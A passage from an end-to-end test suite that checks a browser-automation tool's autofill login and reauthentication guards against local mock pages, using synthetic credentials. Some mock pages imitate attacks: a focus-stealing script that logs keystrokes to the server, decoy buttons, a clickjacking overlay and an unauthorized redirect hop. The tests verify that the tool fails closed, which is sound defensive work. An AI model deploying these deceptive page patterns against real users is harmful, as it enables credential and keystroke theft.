            "Two-step native autofill for synth-bob",
            ...stack.targetArgs(chrome),
          );
          recordLogin("2step_account_hint_native_autofill", "real_chrome_pm", twoStepStarted);
          expect(reply).toMatchObject({
            outcome: "authenticated",
            autofill_used: true,
            final_origin: auth.multiOrigin,
            final_path: "/dashboard",
          });
          expect(auth.multiPosts).toContainEqual({
            username: "synth-bob",
            password: "SynthBobPass!3002",
          });
          expect(JSON.stringify(reply) + stack.journal()).not.toContain("SynthBobPass!3002");
          expect(JSON.stringify(reply) + stack.journal()).not.toContain("SynthAlicePass!3001");
        } finally {
          const owned = await stack.ownedTabs(session);
          await stack.closeSession(chrome, session).catch(() => undefined);
          if (owned.length > 0) {
            await expectGone(owned);
          }
        }
      }

      // 6. Missing saved credential on fresh origin -> owner_handoff_required (no_saved_credential).
      {
        const session = await stack.open(chrome, "login-empty");
        try {
          const noCredStarted = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.freshOrigin,
            "--login-url",
            `${auth.freshOrigin}/auth/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Check missing credential handoff",
            ...stack.targetArgs(chrome),
          );
          recordLogin("missing_saved_credential", "real_chrome_pm", noCredStarted);
          expect(reply).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            autofill_used: false,
          });
          const handoffTabId = Number(reply.tab_id);
          const cardCount = (await chrome.inExtension(
            `chrome.scripting.executeScript({ target: { tabId: ${handoffTabId} }, world: "ISOLATED", func: () => document.querySelectorAll("oxi-browser-use-handoff").length }).then((r) => r[0]?.result ?? 0)`,
          )) as number;
          expect(cardCount).toBe(1);
        } finally {
          const owned = await stack.ownedTabs(session);
          await stack.closeSession(chrome, session).catch(() => undefined);
          if (owned.length > 0) {
            await expectGone(owned);
          }
        }
      }

      // 7. Explicit task-authorized RoutineConsentGrant + spawned login popup state recovery ->
      //    authenticated, consent_accepted: true, recovered_popup: true, lingering popup closed!
      {
        const session = await stack.open(chrome, "login-popup-consent");
        try {
          const grantJson = JSON.stringify({
            origin: auth.soloOrigin,
            scope: "workspace_session_confirm",
            expected_prompt_text: "Keep this browser session active",
            button_label: "Continue",
            decision: "allow",
          });
          const popupStarted = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/login-popup`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Verify popup recovery and routine consent",
            "--routine-consent-json",
            grantJson,
            ...stack.targetArgs(chrome),
          );
          recordLogin("explicit_routine_consent_and_popup_recovery", "mocked_gate", popupStarted);
          expect(reply).toMatchObject({
            outcome: "authenticated",
            autofill_used: true,
            consent_accepted: true,
            recovered_popup: true,
            final_origin: auth.soloOrigin,
            final_path: "/dashboard",
          });
          expect(auth.consentClicks.routine).toBe(1);
          // Lingering popup must already be closed before session_login returned!
          const liveTabs = await chrome.tabs();
          expect(liveTabs.some((t) => t.url.includes("/auth/popup-"))).toBe(false);
        } finally {
          const owned = await stack.ownedTabs(session);
          const closeStart = performance.now();
          await stack.closeSession(chrome, session).catch(() => undefined);
          if (owned.length > 0) {
            await expectGone(owned);
            recordLatency("login_popup_session_close", closeStart);
          }
        }
      }

      // 8 & 9 & 10 & 11. Mocked material/ambiguous consent, mocked MFA/OTP, wrong origin,
      //                  protected domain, and timeout handoff + full cleanup!
      {
        const session = await stack.open(chrome, "login-gates");
        try {
          const benignGrant = JSON.stringify({
            origin: auth.soloOrigin,
            scope: "workspace_session_confirm",
            expected_prompt_text: "Keep this browser session active",
            button_label: "Continue",
            decision: "allow",
          });

          // 8a. Material-obligation consent -> fail closed, 0 clicks!
          const matStarted = performance.now();
          const material = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/consent-material`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Material consent guard",
            "--routine-consent-json",
            benignGrant,
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_material_consent_blocked", "mocked_gate", matStarted);
          expect(material).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "material_consent_required",
            consent_accepted: false,
          });
          expect(auth.consentClicks.material).toBe(0);

          // 8b. Ambiguous consent (2 matching Continue buttons) -> fail closed, 0 clicks!
          const ambStarted = performance.now();
          const ambiguous = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/consent-ambiguous`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Ambiguous consent guard",
            "--routine-consent-json",
            benignGrant,
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_ambiguous_consent_blocked", "mocked_gate", ambStarted);
          expect(ambiguous).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "material_consent_required",
            consent_accepted: false,
          });
          expect(auth.consentClicks.ambiguous).toBe(0);

          // 8c. Transparent (opacity: 0) clickjacking overlay covering granted consent button -> fail closed, 0 clicks!
          const overlayStarted = performance.now();
          const overlay = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/consent-overlay`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Overlay hit-test guard",
            "--routine-consent-json",
            benignGrant,
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_overlay_consent_blocked", "mocked_gate", overlayStarted);
          expect(overlay).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "material_consent_required",
            consent_accepted: false,
          });
          expect(auth.consentClicks.overlay).toBe(0);

          // 8d. Unmatched inline permission prompt on authenticated_url_prefix -> fail closed, 0 clicks!
          const inlineStarted = performance.now();
          const inlineUnmatched = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/dashboard/inline-consent`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Inline unmatched consent guard",
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_inline_unmatched_consent_blocked", "mocked_gate", inlineStarted);
          expect(inlineUnmatched).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "material_consent_required",
            consent_accepted: false,
          });
          expect(auth.consentClicks.unmatched).toBe(0);

          // 8e. Cross-origin / opaque iframe embedded on authenticated_url_prefix -> fail closed!
          const opaqueStarted = performance.now();
          const opaqueIframe = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/dashboard/opaque-iframe`,
            "--authenticated-prefix",
            "/dashboard",
            "--timeout-ms",
            "1500",
            "--purpose",
            "Opaque cross-origin iframe guard",
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_opaque_iframe_blocked", "mocked_gate", opaqueStarted);
          expect(opaqueIframe).toMatchObject({
            outcome: "owner_handoff_required",
            autofill_used: false,
          });

          // 9. Mocked MFA/OTP prompt -> fail closed user_presence_or_mfa_required + HandoffCard!
          const mfaStarted = performance.now();
          const mfa = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/mfa`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Mocked MFA handoff",
            ...stack.targetArgs(chrome),
          );
          recordLogin("mocked_mfa_otp_handoff", "mocked_gate", mfaStarted);
          expect(mfa).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "user_presence_or_mfa_required",
          });
          const mfaCard = (await chrome.inExtension(
            `chrome.scripting.executeScript({ target: { tabId: ${Number(mfa.tab_id)} }, world: "ISOLATED", func: () => document.querySelectorAll("oxi-browser-use-handoff").length }).then((r) => r[0]?.result ?? 0)`,
          )) as number;
          expect(mfaCard).toBe(1);

          // 10a. Wrong origin redirect -> owner_handoff_required (wrong_origin)
          const wrongOriginStarted = performance.now();
          const wrongOrigin = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.freshOrigin,
            "--login-url",
            `${auth.freshOrigin}/auth/wrong-origin`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Wrong origin guard",
            ...stack.targetArgs(chrome),
          );
          recordLogin("wrong_origin_handoff", "mocked_gate", wrongOriginStarted);
          expect(wrongOrigin).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "wrong_origin",
          });

          // 10b. Protected domain (localhost) -> Refusal::ProtectedDomain!
          const protectedOrigin = auth.soloOrigin.replace("127.0.0.1", "localhost");
          const protRefused = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            protectedOrigin,
            "--login-url",
            `${protectedOrigin}/auth/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Protected domain guard",
            ...stack.targetArgs(chrome),
          );
          expect(isObject(protRefused.error) && protRefused.error.code).toBe("protected_domain");

          // 11. Short timeout -> owner_handoff_required (login_timeout) + verified cleanup on close!
          const timeoutStarted = performance.now();
          const timedOut = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/slow`,
            "--authenticated-prefix",
            "/dashboard",
            "--timeout-ms",
            "1000",
            "--purpose",
            "Timeout guard",
            ...stack.targetArgs(chrome),
          );
          recordLogin("timeout_handoff", "mocked_gate", timeoutStarted);
          expect(timedOut).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "login_timeout",
          });

          // 11b. Mid-login abort via session close while /auth/slow is in flight cleans up all tabs cleanly.
          const abortLogin = stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            auth.soloOrigin,
            "--login-url",
            `${auth.soloOrigin}/auth/slow`,
            "--authenticated-prefix",
            "/dashboard",
            "--timeout-ms",
            "10000",
            "--purpose",
            "Mid-login abort cleanup check",
            ...stack.targetArgs(chrome),
          );
          await Bun.sleep(250);
          const ownedBeforeAbort = await stack.ownedTabs(session);
          const closeStart = performance.now();
          const closed = await stack.closeSession(chrome, session);
          expect(closed.surviving_tabs).toBe(0);
          await abortLogin.catch(() => undefined);
          await expectGone(ownedBeforeAbort);
          recordLatency("login_abort_session_close", closeStart);
        } finally {
          const owned = await stack.ownedTabs(session);
          if (owned.length > 0) {
            await stack.closeSession(chrome, session).catch(() => undefined);
            await expectGone(owned);
          }
        }
      }

      // Confirm full local diagnostic journal captured metadata-only session_login events with 0 secrets.
      const journal = stack.journal();
      expect(journal).toContain('"session_login"');
      for (const secret of [
        "SynthSoloPass!8192",
        "SynthSoloCookie777",
        "NeverExposeQuerySecret",
        "SynthBobPass!3002",
        "SynthAlicePass!3001",
      ]) {
        expect(journal).not.toContain(secret);
      }

      // Personal owner tab remained untouched across all login runs, handoffs, and aborts.
      expect((await chrome.tabs()).some((tab) => tab.id === ownerTab)).toBe(true);

      console.info(`[oxi-e2e-login-latency] samples=${JSON.stringify(loginLatencies)}`);
    } finally {
      await chrome.selectTelemetry("off").catch(() => undefined);
      await auth.stop();
    }
  }, 180_000);

  test("executes localized Google-style cross-origin reauth and fails closed on username-less native Views password popups", async () => {
    const soloPosts: string[] = [];
    const soloKeys: string[] = [];
    const multiPosts: string[] = [];
    const multiKeys: string[] = [];
    const emptyPosts: string[] = [];
    const emptyKeys: string[] = [];
    const stolenFocusKeys: string[] = [];
    const idpPosts: { identifier: string; password: string }[] = [];
    const modalKkPosts: string[] = [];
    const recordedReports: JsonObject[] = [];
    const reauthLatencies: { scenario: string; ms: number }[] = [];
    let decoyClicks = 0;
    let reauthAppOrigin = "";
    let reauthIdpOrigin = "";
    let reauthEmptyOrigin = "";

    const recordReauth = (scenario: string, startedMs: number): void => {
      reauthLatencies.push({
        scenario,
        ms: Math.round((performance.now() - startedMs) * 10) / 10,
      });
    };

    const reauthSoloServer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      async fetch(request) {
        const { pathname, searchParams } = new URL(request.url);
        if (pathname === "/key-log" && request.method === "POST") {
          const k = searchParams.get("key") ?? "";
          if (k.length > 0) {
            stolenFocusKeys.push(k);
          }
          return new Response(null, { status: 204 });
        }
        if (pathname === "/solo-key" && request.method === "POST") {
          const k = searchParams.get("key") ?? "";
          if (k.length > 0) {
            soloKeys.push(k);
          }
          return new Response(null, { status: 204 });
        }
        if (pathname === "/decoy-clicked" && request.method === "POST") {
          decoyClicks += 1;
          return new Response("ok");
        }
        if (pathname === "/reauth" && request.method === "GET") {
          return authHtml(
            "Password-Only Reauth",
            `<h1>Confirm your password</h1>
<form method="POST" action="/reauth">
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="continue" type="submit">Continue</button>
</form>
<script>
document.addEventListener("keydown", (ev) => {
  if (ev.key === "Enter") {
    fetch("/solo-key?key=Enter", { method: "POST" });
  }
});
</script>`,
          );
        }
        if (pathname === "/reauth" && request.method === "POST") {
          const form = await request.formData();
          const password = String(form.get("password") ?? "");
          soloPosts.push(password);
          return authHtml("Reauth Failed", '<p role="alert">Incorrect password</p>');
        }
        if (pathname === "/reauth-material" && request.method === "GET") {
          return authHtml(
            "Synthetic confirmation",
            `<section role="dialog">
  <p>Continue to accept the new Terms of Service</p>
  <form onsubmit="event.preventDefault();fetch('/decoy-clicked',{method:'POST'})">
    <input type="password" autocomplete="current-password">
    <button type="submit">Continue</button>
  </form>
</section>`,
          );
        }
        if (pathname === "/reauth-modal-kk" && request.method === "GET") {
          return authHtml(
            "Құпия сөзді растау",
            `<section role="dialog" aria-label="Құпия сөзді растау">
  <h2>Кіруді растау</h2>
  <div data-identifier="synth-reauth-solo@corp.example">synth-reauth-solo@corp.example</div>
  <form id="kk-modal-form" method="POST" action="/reauth-modal-kk">
    <input type="email" name="identifier" autocomplete="username" value="synth-reauth-solo@corp.example" readonly tabindex="-1" aria-hidden="true" style="position:absolute;left:-10000px;top:0;width:1px;height:1px;overflow:hidden">
    <label>Құпия сөз <input id="password" name="password" type="password" autocomplete="current-password"></label>
    <button id="kk-forgot" type="button" onclick="fetch('/decoy-clicked',{method:'POST'})">Құпия сөзді ұмыттыңыз ба?</button>
    <button id="kk-next" type="button" onclick="document.getElementById('kk-modal-form').submit()">Келесі</button>
  </form>
</section>`,
          );
        }
        if (pathname === "/reauth-modal-kk" && request.method === "POST") {
          const form = await request.formData();
          const password = String(form.get("password") ?? "");
          modalKkPosts.push(password);
          if (password === "SynthReauthSolo!5001") {
            return new Response(null, {
              status: 302,
              headers: { location: "/reauth-ok?token=NeverLeakSoloReauthQuery" },
            });
          }
          return authHtml("Қате", '<p role="alert">Қате құпия сөз</p>');
        }
        if (pathname === "/reauth-steal-focus" && request.method === "GET") {
          return authHtml(
            "Focus Steal Guard",
            `<h1>Confirm your password</h1>
<div><input id="decoy-focus" name="decoy" type="search" autocomplete="off" placeholder="Search"></div>
<form method="POST" action="/reauth">
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="continue" type="submit">Continue</button>
</form>
<script>
document.getElementById("password").addEventListener("focus", () => {
  document.getElementById("decoy-focus").focus();
});
document.addEventListener("keydown", (ev) => {
  if (ev.key === "ArrowDown" || ev.key === "ArrowUp" || ev.key === "Enter") {
    fetch("/key-log?key=" + encodeURIComponent(ev.key), { method: "POST" });
  }
});
</script>`,
          );
        }
        if (pathname === "/reauth-wrong-chip" && request.method === "GET") {
          return authHtml(
            "Wrong Account Chip",
            `<h1>Confirm your password</h1>
<div data-identifier="synth-other@corp.example">synth-other@corp.example</div>
<form method="POST" action="/reauth">
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="continue" type="submit">Continue</button>
</form>`,
          );
        }
        if (pathname === "/reauth-ok") {
          return authHtml("Reauth Complete", "<h1>Re-authenticated cleanly</h1>");
        }
        return authHtml("Not Found", "<p>Unknown route</p>");
      },
    });

    const reauthMultiServer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      async fetch(request) {
        const { pathname, searchParams } = new URL(request.url);
        if (pathname === "/multi-key" && request.method === "POST") {
          const k = searchParams.get("key") ?? "";
          if (k.length > 0) {
            multiKeys.push(k);
          }
          return new Response(null, { status: 204 });
        }
        if (pathname === "/reauth" && request.method === "GET") {
          return authHtml(
            "Ambiguous Password-Only Reauth",
            `<h1>Confirm your password</h1>
<form method="POST" action="/reauth">
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="continue" type="submit">Continue</button>
</form>
<script>
document.addEventListener("keydown", (ev) => {
  if (ev.key === "Enter") {
    fetch("/multi-key?key=Enter", { method: "POST" });
  }
});
</script>`,
          );
        }
        if (pathname === "/reauth" && request.method === "POST") {
          const form = await request.formData();
          multiPosts.push(String(form.get("password") ?? ""));
          return authHtml("Unexpected Submit", "<p>Ambiguous account must not submit</p>");
        }
        return authHtml("Not Found", "<p>Unknown route</p>");
      },
    });

    const reauthEmptyServer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      async fetch(request) {
        const { pathname, searchParams } = new URL(request.url);
        if (pathname === "/empty-key" && request.method === "POST") {
          const k = searchParams.get("key") ?? "";
          if (k.length > 0) {
            emptyKeys.push(k);
          }
          return new Response(null, { status: 204 });
        }
        if (pathname === "/reauth" && request.method === "GET") {
          return authHtml(
            "Zero Saved Credentials",
            `<h1>Confirm your password</h1>
<form method="POST" action="/reauth">
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="continue" type="submit">Continue</button>
</form>
<script>
document.addEventListener("keydown", (ev) => {
  if (ev.key === "Enter") {
    fetch("/empty-key?key=Enter", { method: "POST" });
  }
});
</script>`,
          );
        }
        if (pathname === "/reauth" && request.method === "POST") {
          const form = await request.formData();
          emptyPosts.push(String(form.get("password") ?? ""));
          return authHtml("Unexpected Submit", "<p>Empty form must not submit</p>");
        }
        return authHtml("Not Found", "<p>Unknown route</p>");
      },
    });

    const reauthIdpServer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      async fetch(request) {
        const { pathname } = new URL(request.url);
        if (pathname === "/decoy-clicked" && request.method === "POST") {
          decoyClicks += 1;
          return new Response("ok");
        }
        if (pathname === "/v3/reauth" && request.method === "GET") {
          return authHtml(
            "Подтвердите личность",
            `<h1>Добро пожаловать</h1>
<div data-identifier="synth-idp-bob@corp.example">synth-idp-bob@corp.example</div>
<form id="reauth-form" method="POST" action="/v3/reauth">
  <input type="email" name="identifier" autocomplete="username" value="synth-idp-bob@corp.example" readonly tabindex="-1" aria-hidden="true" style="position:absolute;left:-10000px;top:0;width:1px;height:1px;overflow:hidden">
  <label>Введите пароль <input id="password" name="Passwd" type="password" autocomplete="current-password"></label>
  <button id="forgot" type="button" onclick="fetch('/decoy-clicked',{method:'POST'})">Забыли пароль?</button>
  <div id="passwordNext">
    <button id="next-btn" type="button" onclick="document.getElementById('reauth-form').submit()"><span>Далее</span></button>
  </div>
</form>`,
          );
        }
        if (pathname === "/v3/reauth" && request.method === "POST") {
          const form = await request.formData();
          const identifier = String(form.get("identifier") ?? "");
          const password = String(form.get("Passwd") ?? "");
          idpPosts.push({ identifier, password });
          if (identifier === "synth-idp-bob@corp.example" && password === "SynthIdpBob!5302") {
            return new Response(null, {
              status: 302,
              headers: {
                location: `${reauthAppOrigin}/reauth-complete?state=NeverLeakReauthQuery`,
              },
            });
          }
          return authHtml("Ошибка входа", '<p role="alert">Неверный пароль. Повторите попытку</p>');
        }
        if (pathname === "/ru-mfa") {
          return authHtml(
            "Двухэтапная аутентификация",
            `<h1>Двухэтапная аутентификация</h1>
<p>Подтвердите, что вы не робот и введите код подтверждения.</p>
<form method="POST" action="/ru-mfa">
  <label>Код подтверждения <input id="code" name="code" type="text"></label>
  <button type="submit">Далее</button>
</form>`,
          );
        }
        if (pathname === "/kk-mfa") {
          return authHtml(
            "Екі факторлы аутентификация",
            `<h1>Екі факторлы аутентификация</h1>
<p>Растау коды қажет.</p>
<form method="POST" action="/kk-mfa">
  <label>Растау коды <input id="code" name="code" type="text"></label>
  <button type="submit">Келесі</button>
</form>`,
          );
        }
        if (pathname === "/ru-rejected") {
          return authHtml("Ошибка входа", '<p role="alert">Неверный пароль. Повторите попытку</p>');
        }
        return authHtml("Not Found", "<p>Unknown route</p>");
      },
    });

    const reauthAppServer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      fetch(request) {
        const { pathname } = new URL(request.url);
        if (pathname === "/start-reauth") {
          return new Response(null, {
            status: 302,
            headers: { location: `${reauthIdpOrigin}/v3/reauth` },
          });
        }
        if (pathname === "/reauth-evil-hop") {
          return new Response(null, {
            status: 302,
            headers: { location: `${reauthEmptyOrigin}/reauth` },
          });
        }
        if (pathname === "/reauth-complete") {
          return authHtml("App Reauth Done", "<h1>Workspace re-authenticated</h1>");
        }
        return authHtml("Not Found", "<p>Unknown route</p>");
      },
    });

    const reauthSoloOrigin = `http://127.0.0.1:${reauthSoloServer.port}`;
    const reauthMultiOrigin = `http://127.0.0.1:${reauthMultiServer.port}`;
    reauthEmptyOrigin = `http://127.0.0.1:${reauthEmptyServer.port}`;
    reauthIdpOrigin = `http://127.0.0.1:${reauthIdpServer.port}`;
    reauthAppOrigin = `http://127.0.0.1:${reauthAppServer.port}`;

    try {
      await chrome.selectTelemetry("full");

      // Seed disposable synthetic credentials strictly through real chrome://password-manager/passwords UI.
      await seedChromePassword(
        chrome,
        reauthSoloOrigin,
        "synth-reauth-solo@corp.example",
        "SynthReauthSolo!5001",
      );
      await seedChromePassword(
        chrome,
        reauthMultiOrigin,
        "synth-multi-1@corp.example",
        "SynthMultiPass!5201",
      );
      await seedChromePassword(
        chrome,
        reauthMultiOrigin,
        "synth-multi-2@corp.example",
        "SynthMultiPass!5202",
      );
      await seedChromePassword(
        chrome,
        reauthIdpOrigin,
        "synth-idp-alice@corp.example",
        "SynthIdpAlice!5301",
      );
      await seedChromePassword(
        chrome,
        reauthIdpOrigin,
        "synth-idp-bob@corp.example",
        "SynthIdpBob!5302",
      );

      // 1. Legitimate Google-style cross-origin reauth (app -> idp via --allowed-auth-origin -> app):
      //    locked [data-identifier] + hidden autocomplete="username" matching account_hint,
      //    2 saved accounts on idp, localized "Далее" #passwordNext <button type="button">
      //    alongside "Забыли пароль?" decoy button -> exact authorized account selected!
      {
        const session = await stack.open(chrome, "reauth-cross-origin");
        try {
          const started = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin,
            "--login-url",
            `${reauthAppOrigin}/start-reauth`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--account-hint",
            "synth-idp-bob@corp.example",
            "--purpose",
            "Localized Google-style cross-origin reauth",
            ...stack.targetArgs(chrome),
          );
          recordReauth("google_style_cross_origin_ru_reauth", started);
          recordedReports.push(reply);
          expect(reply).toMatchObject({
            outcome: "authenticated",
            handoff_reason: null,
            final_origin: reauthAppOrigin,
            final_path: "/reauth-complete",
            autofill_used: true,
          });
          expect(decoyClicks).toBe(0);
          expect(idpPosts).toEqual([
            { identifier: "synth-idp-bob@corp.example", password: "SynthIdpBob!5302" },
          ]);
        } finally {
          await closeAndVerify(session);
        }
      }

      // 2. Modal [role="dialog"] Kazakh login form with hidden username + "Келесі" submit button
      //    and "Құпия сөзді ұмыттыңыз ба?" decoy -> NOT misclassified as modalConsent, authenticates!
      {
        const session = await stack.open(chrome, "reauth-modal-kk");
        try {
          const started = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthSoloOrigin,
            "--login-url",
            `${reauthSoloOrigin}/reauth-modal-kk`,
            "--authenticated-prefix",
            "/reauth-ok",
            "--account-hint",
            "synth-reauth-solo@corp.example",
            "--purpose",
            "Kazakh modal login dialog guard",
            ...stack.targetArgs(chrome),
          );
          recordReauth("kk_modal_login_dialog_reauth", started);
          recordedReports.push(reply);
          expect(reply).toMatchObject({
            outcome: "authenticated",
            handoff_reason: null,
            final_origin: reauthSoloOrigin,
            final_path: "/reauth-ok",
            autofill_used: true,
          });
          expect(decoyClicks).toBe(0);
          expect(modalKkPosts).toEqual(["SynthReauthSolo!5001"]);
        } finally {
          await closeAndVerify(session);
        }
      }

      // Material text outside the form still belongs to the enclosing login dialog.
      {
        const session = await stack.open(chrome, "reauth-material");
        try {
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthSoloOrigin,
            "--login-url",
            `${reauthSoloOrigin}/reauth-material`,
            "--authenticated-prefix",
            "/reauth-ok",
            "--purpose",
            "Synthetic material prompt handoff",
            ...stack.targetArgs(chrome),
          );
          recordedReports.push(reply);
          expect(reply).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "material_consent_required",
            consent_accepted: false,
          });
          expect(decoyClicks).toBe(0);
        } finally {
          await closeAndVerify(session);
        }
      }

      // 3. Username-less password-only forms (1, 2, and 0 saved credentials) under chrome.debugger:
      //    Chromium intentionally marks extension chrome.debugger key events skip_if_unhandled=true
      //    before AutofillPopupControllerImpl::HandleKeyPressEvent, so all three fail closed cleanly
      //    to owner_handoff_required (no_saved_credential) with zero Enter, zero fill, zero submit!
      for (const [label, origin, keys, posts] of [
        ["password_only_1cred_fail_closed", reauthSoloOrigin, soloKeys, soloPosts],
        ["password_only_2cred_fail_closed", reauthMultiOrigin, multiKeys, multiPosts],
        ["password_only_0cred_fail_closed", reauthEmptyOrigin, emptyKeys, emptyPosts],
      ] as const) {
        const session = await stack.open(chrome, label);
        try {
          const started = performance.now();
          const reply = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            origin,
            "--login-url",
            `${origin}/reauth`,
            "--authenticated-prefix",
            "/reauth-ok",
            "--purpose",
            "Username-less password-only fail-closed check",
            ...stack.targetArgs(chrome),
          );
          recordReauth(label, started);
          recordedReports.push(reply);
          expect(reply).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            autofill_used: false,
          });
          expect(keys).toEqual([]);
          expect(posts).toEqual([]);
        } finally {
          await closeAndVerify(session);
        }
      }

      // 4. Negative focus-loss, wrong locked [data-identifier], unauthorized 3rd-origin hop,
      //    and invalid/protected --allowed-auth-origin CLI refusal guards.
      {
        const session = await stack.open(chrome, "reauth-negative-guards");
        try {
          // 4a. Focus stolen on click -> fail closed with ZERO ArrowDown/ArrowUp/Enter keys!
          const stealStarted = performance.now();
          const stolen = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthSoloOrigin,
            "--login-url",
            `${reauthSoloOrigin}/reauth-steal-focus`,
            "--authenticated-prefix",
            "/reauth-ok",
            "--purpose",
            "Focus theft negative guard",
            ...stack.targetArgs(chrome),
          );
          recordReauth("focus_stolen_negative_guard", stealStarted);
          recordedReports.push(stolen);
          expect(stolen).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            autofill_used: false,
          });
          await Bun.sleep(100);
          expect(stolenFocusKeys).toEqual([]);
          expect(soloPosts).toEqual([]);

          // 4b. Locked [data-identifier] mismatches account_hint -> account_picker_required, zero fill/submit!
          const chipStarted = performance.now();
          const wrongChip = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthSoloOrigin,
            "--login-url",
            `${reauthSoloOrigin}/reauth-wrong-chip`,
            "--authenticated-prefix",
            "/reauth-ok",
            "--account-hint",
            "synth-reauth-solo@corp.example",
            "--purpose",
            "Locked identifier mismatch guard",
            ...stack.targetArgs(chrome),
          );
          recordReauth("locked_identifier_mismatch_guard", chipStarted);
          recordedReports.push(wrongChip);
          expect(wrongChip).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "account_picker_required",
            autofill_used: false,
          });
          expect(soloPosts).toEqual([]);

          // 4c. Redirect to unauthorized 3rd origin outside allowed_auth_origins -> wrong_origin!
          const evilHopStarted = performance.now();
          const evilHop = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin,
            "--login-url",
            `${reauthAppOrigin}/reauth-evil-hop`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Unauthorized 3rd origin hop guard",
            ...stack.targetArgs(chrome),
          );
          recordReauth("unauthorized_third_origin_hop", evilHopStarted);
          recordedReports.push(evilHop);
          expect(evilHop).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "wrong_origin",
            autofill_used: false,
          });

          // 4d. Wildcard and protected domain in --allowed-auth-origin fail closed at contract/daemon!
          const wildcardRefused = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            "https://*.idp.example",
            "--login-url",
            `${reauthAppOrigin}/start-reauth`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Wildcard hop refusal check",
            ...stack.targetArgs(chrome),
          );
          expect(isObject(wildcardRefused.error) && wildcardRefused.error.code).toBe(
            "invalid_configuration",
          );

          const protectedHopRefused = await stack.cli(
            "session",
            "login",
            session.sessionId,
